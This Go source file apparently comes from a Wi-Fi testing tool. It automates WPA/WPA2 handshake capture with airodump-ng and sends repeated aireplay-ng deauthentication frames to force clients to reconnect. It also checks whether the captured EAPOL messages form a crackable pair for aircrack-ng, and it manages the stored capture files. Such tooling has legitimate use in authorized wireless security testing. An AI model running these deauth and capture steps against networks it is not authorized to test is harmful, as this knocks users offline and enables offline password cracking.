package attack

import (
	"context"
	"fmt"
	"io"
	"os"
	"path/filepath"
	"regexp"
	"sort"
	"strconv"
	"strings"
	"sync"
	"time"

	"github.com/addxemmm/wifi-test-tool/internal/job"
	"github.com/addxemmm/wifi-test-tool/internal/sysop"
	"github.com/addxemmm/wifi-test-tool/internal/wifi"
)

// HandshakeRequest configures a WPA/WPA2 4-way handshake capture.
type HandshakeRequest struct {
	Interface  string `json:"interface"`
	BSSID      string `json:"bssid"`
	Channel    int    `json:"channel"`
	Client     string `json:"client,omitempty"`
	TimeoutSec int    `json:"timeout_sec"`
	AutoDeauth bool   `json:"auto_deauth"`
	Force      bool   `json:"force,omitempty"`
}

// CaptureFile describes a stored pcap in the captures directory.
type CaptureFile struct {
	Name      string    `json:"name"`
	SizeBytes int64     `json:"size_bytes"`
	Modified  time.Time `json:"modified"`
}

var fileNameRe = regexp.MustCompile(`^[A-Za-z0-9][A-Za-z0-9._-]{0,119}$`)

// StartHandshake starts an airodump-ng capture job that looks for a complete
// 4-way handshake, optionally deauthenticating a client to force one.
func (s *Service) StartHandshake(ctx context.Context, req HandshakeRequest) (*job.Job, error) {
	if err := wifi.ValidateInterfaceName(req.Interface); err != nil {
		return nil, err
	}
	bssid, err := wifi.NormalizeMAC(req.BSSID)
	if err != nil {
		return nil, err
	}
	client := ""
	if strings.TrimSpace(req.Client) != "" {
		client, err = wifi.NormalizeMAC(req.Client)
		if err != nil {
			return nil, &wifi.ValidationError{Field: "client", Message: "invalid client MAC address"}
		}
	}
	if !wifi.ValidChannel(req.Channel) {
		return nil, &wifi.ValidationError{Field: "channel", Message: "channel must be 1-14 or a supported 5 GHz channel"}
	}
	if err := wifi.RejectIfUplink(ctx, s.runner, req.Interface, req.Force); err != nil {
		return nil, err
	}
	timeout := req.TimeoutSec
	if timeout == 0 {
		timeout = 120
	}
	if timeout < 10 || timeout > 1800 {
		return nil, &wifi.ValidationError{Field: "timeout_sec", Message: "timeout_sec must be between 10 and 1800"}
	}
	title := fmt.Sprintf("握手包抓取 %s (ch %d)", bssid, req.Channel)
	return s.jobs.Start(ctx, "handshake", title, "", job.Spec{}, func(runCtx context.Context, j *job.Job) (map[string]any, error) {
		return s.runHandshake(runCtx, j, req, bssid, client, timeout)
	}), nil
}

func (s *Service) runHandshake(runCtx context.Context, j *job.Job, req HandshakeRequest, bssid, client string, timeout int) (map[string]any, error) {
	if err := os.MkdirAll(s.cfg.CapturesDir, 0o755); err != nil {
		return nil, fmt.Errorf("create captures dir: %w", err)
	}
	start := time.Now()
	safe := strings.ReplaceAll(bssid, ":", "")
	prefix := filepath.Join(s.cfg.CapturesDir, fmt.Sprintf("hs-%s-%s-%s", safe, start.Format("20060102-150405"), captureSuffix(j)))
	capPath := prefix + "-01.cap"
	baseResult := map[string]any{
		"interface": req.Interface,
		"bssid":     bssid,
		"channel":   req.Channel,
		"client":    client,
		"capture":   filepath.Base(capPath),
		"complete":  false,
	}

	mon, err := wifi.AcquireMonitor(runCtx, s.runner, req.Interface)
	if err != nil {
		return nil, err
	}
	defer mon.Close()
	_ = wifi.SetMonitorChannel(runCtx, s.runner, mon.Name, req.Channel)

	args := []string{"--bssid", bssid, "--channel", strconv.Itoa(req.Channel), "--output-format", "pcap,csv", "-w", prefix, mon.Name}
	j.Logf("$ %s", sysop.FormatCommand("airodump-ng", args...))
	watcher := newHandshakeWatcher()
	out := io.MultiWriter(j, watcher)
	cmd := sysop.NewManagedCommand("airodump-ng", args...)
	cmd.Env = append(os.Environ(), "TERM=dumb")
	cmd.Stdout = out
	cmd.Stderr = out
	defer cleanupAirodumpAux(prefix)
	if err := cmd.Start(); err != nil {
		return nil, fmt.Errorf("start airodump-ng: %w", err)
	}
	done := make(chan error, 1)
	go func() { done <- cmd.Wait() }()

	exitedEarly := false
	var earlyErr error
	stopCapture := func() {
		sysop.InterruptProcess(cmd)
		select {
		case <-done:
		case <-time.After(3 * time.Second):
			sysop.KillProcess(cmd)
			<-done
		}
	}

	ticker := time.NewTicker(2 * time.Second)
	defer ticker.Stop()
	deadline := time.NewTimer(time.Duration(timeout) * time.Second)
	defer deadline.Stop()
	complete := false
	timedOut := false
	msgs := []int{}
	lastDeauth := time.Time{}

loop:
	for {
		select {
		case waitErr := <-done:
			exitedEarly = true
			earlyErr = waitErr
			break loop
		case <-runCtx.Done():
			stopCapture()
			baseResult["handshake_messages"] = msgs
			return baseResult, runCtx.Err()
		case <-deadline.C:
			timedOut = true
			break loop
		case <-ticker.C:
			if _, statErr := os.Stat(capPath); statErr == nil {
				if m, qerr := EAPOLMessages(runCtx, s.runner, capPath); qerr == nil && len(m) > 0 {
					msgs = m
					if hasCompleteHandshake(m) {
						complete = true
						break loop
					}
				}
			}
			if watcher.Seen() {
				complete = true
				break loop
			}
			if req.AutoDeauth && time.Since(lastDeauth) >= 8*time.Second {
				lastDeauth = time.Now()
				target := client
				if target == "" {
					target = firstClientFromCSV(prefix+"-01.csv", bssid)
				}
				if target == "" {
					j.Logf("[auto-deauth] waiting for an associated client to appear")
				} else {
					dargs := []string{"-0", "3", "-a", bssid, "-c", target, "-D", mon.Name}
					j.Logf("$ %s", sysop.FormatCommand("aireplay-ng", dargs...))
					dres, derr := s.runner.Run(runCtx, 10*time.Second, []string{"TERM=dumb"}, "aireplay-ng", dargs...)
					if derr != nil {
						j.Logf("[auto-deauth] error: %v", derr)
					} else if !dres.OK() {
						j.Logf("[auto-deauth] exit %d: %s", dres.ExitCode, strings.TrimSpace(sysop.TailLines(dres.Combined, 2)))
					}
				}
			}
			j.UpdateResult(map[string]any{
				"capture":            filepath.Base(capPath),
				"complete":           complete,
				"handshake_messages": msgs,
				"elapsed_sec":        int(time.Since(start).Seconds()),
			})
		}
	}
	if !exitedEarly {
		stopCapture()
	}

	// Final evaluation of the capture file.
	if _, statErr := os.Stat(capPath); statErr == nil {
		if m, qerr := EAPOLMessages(context.Background(), s.runner, capPath); qerr == nil && len(m) > 0 {
			msgs = m
			if hasCompleteHandshake(m) {
				complete = true
			}
		}
	}
	if watcher.Seen() {
		complete = true
	}

	if exitedEarly && !complete {
		// airodump-ng normally runs until stopped; an early exit is a failure.
		msg := "airodump-ng exited unexpectedly"
		if earlyErr != nil {
			msg = "airodump-ng exited unexpectedly: " + earlyErr.Error()
		}
		if tail := sysop.TailLines(j.LogString(), 4); tail != "" {
			msg += " — " + tail
		}
		os.Remove(capPath)
		return baseResult, fmt.Errorf("%s", msg)
	}

	var size int64
	if info, statErr := os.Stat(capPath); statErr == nil {
		size = info.Size()
	} else {
		baseResult["capture"] = ""
	}
	// Remove other output files but keep the capture.
	baseResult["capture_bytes"] = size
	baseResult["handshake_messages"] = msgs
	baseResult["complete"] = complete
	baseResult["timed_out"] = timedOut
	baseResult["elapsed_sec"] = int(time.Since(start).Seconds())
	baseResult["monitor_interface"] = mon.Name
	if complete {
		j.Logf("[+] 4-way handshake captured: %s (%d bytes)", filepath.Base(capPath), size)
	} else {
		j.Logf("[-] no complete 4-way handshake captured within %ds", timeout)
	}
	if size == 0 {
		os.Remove(capPath)
		baseResult["capture"] = ""
	}
	return baseResult, nil
}

// handshakeWatcher keeps a short rolling tail of airodump-ng output so the
// "WPA handshake:" marker is still detected after the job log truncates.
type handshakeWatcher struct {
	mu   sync.Mutex
	buf  string
	seen bool
}

func newHandshakeWatcher() *handshakeWatcher {
	return &handshakeWatcher{}
}

func (w *handshakeWatcher) Write(p []byte) (int, error) {
	w.mu.Lock()
	defer w.mu.Unlock()
	if !w.seen {
		w.buf += string(p)
		if len(w.buf) > 8192 {
			w.buf = w.buf[len(w.buf)-8192:]
		}
		// Strip ANSI escapes before matching; keeping the strip on the rolling
		// buffer also handles sequences split across write chunks.
		if strings.ContainsRune(w.buf, '\x1b') {
			w.buf = ansiSeqRe.ReplaceAllString(w.buf, "")
		}
		if strings.Contains(w.buf, "WPA handshake:") {
			w.seen = true
		}
	}
	return len(p), nil
}

func (w *handshakeWatcher) Seen() bool {
	w.mu.Lock()
	defer w.mu.Unlock()
	return w.seen
}

func cleanupAirodumpAux(prefix string) {
	for _, suffix := range []string{"-01.csv", "-01.kismet.csv", "-01.kismet.netxml", "-01.log.csv"} {
		_ = os.Remove(prefix + suffix)
	}
}

// EAPOLMessages returns the EAPOL key message numbers (1-4) present in a pcap.
func EAPOLMessages(ctx context.Context, runner sysop.Runner, capPath string) ([]int, error) {
	if runner == nil {
		runner = sysop.ExecRunner{}
	}
	res, err := runner.Run(ctx, 15*time.Second, nil, "tshark", "-r", capPath, "-Y", "eapol", "-T", "fields", "-e", "wlan_rsna_eapol.keydes.msgnr")
	if err != nil {
		return nil, err
	}
	if !res.OK() {
		return nil, fmt.Errorf("tshark: %s", strings.TrimSpace(sysop.TailLines(res.Combined, 2)))
	}
	seen := map[int]bool{}
	for _, line := range strings.Split(res.Stdout, "\n") {
		line = strings.TrimSpace(line)
		if line == "" {
			continue
		}
		fields := strings.Fields(line)
		if len(fields) == 0 {
			continue
		}
		if n, convErr := strconv.Atoi(fields[0]); convErr == nil && n >= 1 && n <= 4 {
			seen[n] = true
		}
	}
	out := make([]int, 0, len(seen))
	for n := range seen {
		out = append(out, n)
	}
	sort.Ints(out)
	return out, nil
}

// hasCompleteHandshake reports whether the observed EAPOL message numbers are
// sufficient for aircrack-ng to verify a passphrase: the full {1,2,3,4} set
// or any crackable AP/STA pair ({1,2} or {2,3}).
func hasCompleteHandshake(msgs []int) bool {
	seen := map[int]bool{}
	for _, m := range msgs {
		if m >= 1 && m <= 4 {
			seen[m] = true
		}
	}
	if seen[1] && seen[2] && seen[3] && seen[4] {
		return true
	}
	return (seen[1] && seen[2]) || (seen[2] && seen[3])
}

// firstClientFromCSV extracts an associated station MAC for bssid from an
// airodump-ng CSV file.
func firstClientFromCSV(path, bssid string) string {
	data, err := os.ReadFile(path)
	if err != nil {
		return ""
	}
	inStationSection := false
	for _, raw := range strings.Split(string(data), "\n") {
		line := strings.TrimSpace(raw)
		if line == "" {
			continue
		}
		if strings.HasPrefix(line, "Station MAC") {
			inStationSection = true
			continue
		}
		if !inStationSection {
			continue
		}
		parts := strings.Split(line, ",")
		if len(parts) < 6 {
			continue
		}
		mac := strings.ToLower(strings.TrimSpace(parts[0]))
		ap := strings.ToLower(strings.TrimSpace(parts[5]))
		if ap == bssid && wifi.ValidateMAC(mac) == nil {
			return mac
		}
	}
	return ""
}

// ListCaptures lists stored capture files, newest first.
func (s *Service) ListCaptures() ([]CaptureFile, error) {
	entries, err := os.ReadDir(s.cfg.CapturesDir)
	if err != nil {
		if os.IsNotExist(err) {
			return []CaptureFile{}, nil
		}
		return nil, err
	}
	out := make([]CaptureFile, 0, len(entries))
	for _, e := range entries {
		if e.IsDir() {
			continue
		}
		ext := strings.ToLower(filepath.Ext(e.Name()))
		if ext != ".cap" && ext != ".pcap" && ext != ".pcapng" {
			continue
		}
		info, err := e.Info()
		if err != nil {
			continue
		}
		out = append(out, CaptureFile{Name: e.Name(), SizeBytes: info.Size(), Modified: info.ModTime()})
	}
	sort.Slice(out, func(i, j int) bool { return out[i].Modified.After(out[j].Modified) })
	return out, nil
}

// CapturePath resolves a capture filename inside the captures directory.
func (s *Service) CapturePath(name string) (string, error) {
	if !fileNameRe.MatchString(name) || strings.Contains(name, "..") {
		return "", &wifi.ValidationError{Field: "capture", Message: "invalid capture file name"}
	}
	ext := strings.ToLower(filepath.Ext(name))
	if ext != ".cap" && ext != ".pcap" && ext != ".pcapng" {
		return "", &wifi.ValidationError{Field: "capture", Message: "capture must be a .cap, .pcap or .pcapng file"}
	}
	path := filepath.Join(s.cfg.CapturesDir, name)
	info, err := os.Stat(path)
	if err != nil || info.IsDir() {
		return "", fmt.Errorf("capture %q not found: %w", name, os.ErrNotExist)
	}
	return path, nil
}

// DeleteCapture removes a stored capture file.
func (s *Service) DeleteCapture(name string) error {
	path, err := s.CapturePath(name)
	if err != nil {
		return err
	}
	return os.Remove(path)
}
